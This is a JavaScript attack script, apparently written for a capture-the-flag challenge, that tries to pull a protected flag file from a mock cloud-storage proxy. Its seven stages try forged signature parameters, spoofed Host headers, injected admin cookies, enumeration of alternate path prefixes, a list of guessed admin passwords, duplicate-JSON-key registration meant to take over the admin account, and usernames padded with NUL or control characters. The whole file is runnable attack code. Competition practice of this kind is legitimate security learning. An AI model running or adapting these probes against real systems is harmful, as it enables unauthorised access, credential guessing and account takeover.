import { req, login, register } from './cli.mjs';

const B = 'blog-assets-1250000000', K = 'flag-part2.txt';
const P = `/cos/${B}/${K}`;
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1] || t.replace(/\s+/g, ' ').slice(0, 90);
const show = async (label, path, opts) => {
  const r = await req(path, opts);
  console.log(String(r.status).padEnd(4), label.padEnd(58), '|', code(r.text).slice(0, 90));
  return r;
};

console.log('=== 1. presigned-URL style query params (mock may skip role check) ===');
const qs = ['Signature=x', 'signature=x', 'sign=x', 'q-sign-algorithm=sha1&q-ak=x&q-sign-time=1;9&q-key-time=1;9&q-header-list=&q-url-param-list=&q-signature=x',
  'q-signature=x', 'download=1', 'download', 'response-content-type=text/plain', 'presigned=1', 'signed=1', 'auth=1', 'access_key=x', 'SecretId=x'];
for (const q of qs) await show('?' + q.slice(0, 50), P + '?' + q);

console.log('\n=== 2. Host header variants ===');
for (const h of ['localhost', '127.0.0.1', 'localhost:32073', '127.0.0.1:32073', 'internal', 'cos.ap-guangzhou.myqcloud.com', B + '.cos.ap-guangzhou.myqcloud.com'])
  await show('Host: ' + h, P, { headers: { Host: h } });

console.log('\n=== 3. valid sid + extra cookies on /cos/ ===');
const r0 = await register('c' + Math.random().toString(36).slice(2, 9), 'Passw0rd!');
const sid = r0.sid;
console.log('  base sid ->', (await req(P, { sid })).status);
for (const c of [{ role: 'admin' }, { is_admin: '1' }, { admin: '1' }, { user: 'admin' }, { role: 'administrator' }, { isAdmin: 'true' }])
  await show('sid + ' + JSON.stringify(c), P, { sid, headers: { Cookie: `sid=${sid}; ` + Object.entries(c).map(([k, v]) => `${k}=${v}`).join('; ') } });

console.log('\n=== 4. alternate proxy prefixes (gate may be missing elsewhere) ===');
const prefixes = ['/cos', '/api/cos', '/cosproxy', '/proxy', '/oss', '/s3', '/storage', '/files', '/file', '/assets',
  '/static', '/upload', '/uploads', '/download', '/dl', '/bucket', '/obj', '/object', '/cdn', '/media', '/data',
  '/v1/cos', '/api/v1/cos', '/api/storage', '/api/files', '/api/oss', '/_cos', '/cos/', '//cos', '/COS', '/Cos'];
for (const pre of prefixes) {
  const path = pre.replace(/\/$/, '') + '/' + B + '/' + K;
  const r = await req(path);
  if (r.status !== 404 || !/Not Found|no such/i.test(r.text)) {
    console.log(String(r.status).padEnd(4), path.padEnd(58), '|', (code(r.text) || r.text.replace(/\s+/g, ' ')).slice(0, 100));
  }
}
console.log('  (only non-plain-404 shown)');

console.log('\n=== 5. admin login: empty / edge passwords ===');
const pw = ['', ' ', 'admin', 'password', '123456', 'admin123', 'Admin123', 'admin@123', 'root', 'toor',
  'ISCTF', 'isctf', 'isctf2026', 'ISCTF2026', 'blog2026', 'Blog2026', 'coinsheep', 'coin', 'sheep',
  'qwer1234', 'Passw0rd!', 'p@ssw0rd', 'P@ssw0rd', '12345678', '123456789', 'admin888', 'adminadmin'];
for (const p of pw) {
  const r = await req('/api/login', { method: 'POST', body: { username: 'admin', password: p } });
  if (r.status === 200) { console.log('  !!! HIT admin /', JSON.stringify(p), r.text); break; }
}
console.log('  done (no hit printed = all failed)');

console.log('\n=== 6. duplicate JSON keys (raw body) ===');
const dups = [
  ['{"username":"zz1","username":"admin","password":"Passw0rd!"}', 'dup username 2nd=admin'],
  ['{"username":"admin","username":"zz2","password":"Passw0rd!"}', 'dup username 1st=admin'],
  ['{"username":"zz3","password":"a","password":"Passw0rd!"}', 'dup password'],
  ['{"username":"zz4","password":"Passw0rd!","role":"guest","role":"admin"}', 'dup role'],
];
for (const [body, label] of dups) {
  const r = await req('/api/register', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body });
  console.log(String(r.status).padEnd(4), label.padEnd(28), '|', r.text.slice(0, 80), '| sid=', r.sid || '-');
  if (r.status === 200) {
    const lr = await login('admin', 'Passw0rd!');
    console.log('     login admin/Passw0rd! ->', lr.status, lr.text.slice(0, 60));
    const lr2 = await login('admin', 'a');
    console.log('     login admin/a         ->', lr2.status, lr2.text.slice(0, 60));
    const me = await req('/api/me', { sid: r.sid });
    console.log('     me                    ->', me.text.slice(0, 80));
  }
}

console.log('\n=== 7. NUL / exotic suffix usernames ===');
for (const u of ['admin\u0000', 'admin\u0000x', 'admin\r', 'admin\n', 'admin\x0b', 'admin\x0c', 'admin\u00a0', 'admin\u200b']) {
  const r = await req('/api/register', { method: 'POST', body: { username: u, password: 'Passw0rd!' } });
  console.log(String(r.status).padEnd(4), JSON.stringify(u).padEnd(16), '|', r.text.slice(0, 70), r.sid || '');
}
